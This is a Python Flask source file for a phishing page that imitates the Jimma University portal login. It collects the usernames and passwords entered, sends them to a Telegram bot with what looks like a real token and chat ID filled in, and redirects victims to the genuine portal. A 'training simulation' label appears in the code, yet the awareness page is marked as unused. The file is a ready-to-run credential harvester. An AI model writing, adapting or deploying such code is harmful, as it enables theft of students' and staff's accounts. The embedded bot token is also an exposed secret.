import os
from flask import Flask, request, redirect, render_template
import requests

app = Flask(__name__)

# ===== CONFIGURATION =====
# Replace with your actual Telegram Bot token and chat ID
BOT_TOKEN = "8496227572:AAGexS6JbiAbhLcnpqmYb5zEoXjVHqxJcmA"      # e.g., "1234567890:ABCdefGHIjklMNOpqrsTUVwxyz"
CHAT_ID   = "6069018483"        # e.g., "987654321"
# =========================

@app.route('/')
def index():
    """Render the main portal page with login form."""
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    """Receive login credentials, send to Telegram, then redirect to real Jimma portal."""
    username = request.form.get('username', '')
    password = request.form.get('password', '')

    # Prepare the message
    message = (f"🚨 Cybersecurity Training Simulation Login\n"
               f"👤 Username: {username}\n"
               f"🔑 Password: {password}")

    # Send to Telegram only if tokens are configured
    if BOT_TOKEN != "YOUR_BOT_TOKEN" and CHAT_ID != "YOUR_CHAT_ID":
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = {"chat_id": CHAT_ID, "text": message}
        try:
            requests.post(url, data=data, timeout=5)
        except:
            pass  # Silent fail – do not interrupt user flow

    # ⚠️ Redirect to the real Jimma University portal
    return redirect("https://portal.ju.edu.et/")

# Optional: keep the awareness page if you want to use it later
@app.route('/awareness')
def awareness():
    """Show educational phishing awareness page (not used in current flow)."""
    return render_template('awareness.html')

if __name__ == '__main__':
    app.run(debug=True)